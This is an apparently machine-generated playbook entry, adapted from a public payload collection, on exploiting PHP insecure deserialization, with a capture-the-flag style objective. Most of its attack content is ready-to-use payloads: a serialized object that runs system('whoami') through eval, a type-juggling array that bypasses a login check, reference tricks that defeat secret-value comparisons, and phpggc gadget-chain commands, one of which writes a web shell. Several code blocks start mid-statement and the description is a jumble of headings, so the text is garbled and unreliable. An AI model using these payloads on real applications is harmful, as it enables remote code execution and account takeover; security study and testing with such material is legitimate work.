# PHP Deserialization

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D35DBB2C14B1C2E6`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Insecure Deserialization/PHP.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Insecure%20Deserialization/PHP.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** Unknown
**Difficulty:** 

## Description

General Concept Authentication Bypass Object Injection Finding and Using Gadgets Phar Deserialization Real World Examples References

## Concept

The following magic methods will help you for a PHP Object injection wakeup() when an object is unserialized. destruct() when an object is deleted. toString() when an object is converted to a string. Also you should check the Wrapper Phar:// in File Inclusion which use a PHP object injection. Vulnerable code: Craft a payload using existing code inside the application. Basic serialized data a:2:{i:0;s:4:"XVWA";i:1;s:33:"Xtreme Vulnerable Web Application";} Command execution string(68) "O:18:"PHPObjectInjection":1:{s:6:"inject";s:17:"system('whoami');";}"

## Objective

Reproduce the documented solution for PHP Deserialization and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- General Concept
- Type Juggling
- Type Juggling (command 2)
- Object Injection

## Tools

strings, file

## Phases

### analysis: General Concept

The following magic methods will help you for a PHP Object injection wakeup() when an object is unserialized. destruct() when an object is deleted. toString() when an object is converted to a string. Also you should check the Wrapper Phar:// in File Inclusion which use a PHP object injection. Vulnerable code: Craft a payload using existing code inside the application. Basic serialized data a:2:{i:0;s:4:"XVWA";i:1;s:33:"Xtreme Vulnerable Web Application";} Command execution string(68) "O:18:"PHPO

```php
inject)){
                eval($this->inject);
            }
        }
    }
    if(isset($_REQUEST['r'])){  
        $var1=unserialize($_REQUEST['r']);
        if(is_array($var1)){
            echo "".$var1[0]." - ".$var1[1];
        }
    }
    else{
        echo ""; # nothing happens here
    }
?>
```

### analysis: Type Juggling

Vulnerable code: Payload: Because true == "str" is true.

```php
<?php
$data = unserialize($_COOKIE['auth']);

if ($data['username'] == $adminName && $data['password'] == $adminPassword) {
    $admin = true;
} else {
    $admin = false;
}
```

### analysis: Type Juggling (command 2)

Vulnerable code: Payload: Because true == "str" is true.

```php
a:2:{s:8:"username";b:1;s:8:"password";b:1;}
```

### exploitation: Object Injection

Vulnerable code: Payload: We can do an array like this:

```php
secretCode = rand(500000,999999);
    if($obj->guess === $obj->secretCode) {
        echo "Win";
    }
}
?>
```

### exploitation: Object Injection (command 2)

Vulnerable code: Payload: We can do an array like this:

```php
O:13:"ObjectExample":2:{s:10:"secretCode";N;s:5:"guess";R:2;}
```

### exploitation: Object Injection (command 3)

Vulnerable code: Payload: We can do an array like this:

```php
a:2:{s:10:"admin_hash";N;s:4:"hmac";R:2;}
```

### analysis: Finding and Using Gadgets

Also called "PHP POP Chains", they can be used to gain RCE on the system. In PHP source code, look for unserialize() function. Interesting Magic Methods such as construct(), destruct(), call(), callStatic(), get(), set(), isset(), unset(), sleep(), wakeup(), serialize(), unserialize(), toString(), invoke(), set_state(), clone(), and debugInfo(): construct(): PHP allows developers to declare constructor methods for classes. Classes which have a constructor method call this method on each newly-cr

```bash
phpggc monolog/rce1 'phpinfo();' -s
phpggc monolog/rce1 assert 'phpinfo()'
phpggc swiftmailer/fw1 /var/www/html/shell.php /tmp/data
phpggc Monolog/RCE2 system 'id' -p phar -o /tmp/testinfo.ini
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Insecure Deserialization/PHP.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Insecure%20Deserialization/PHP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
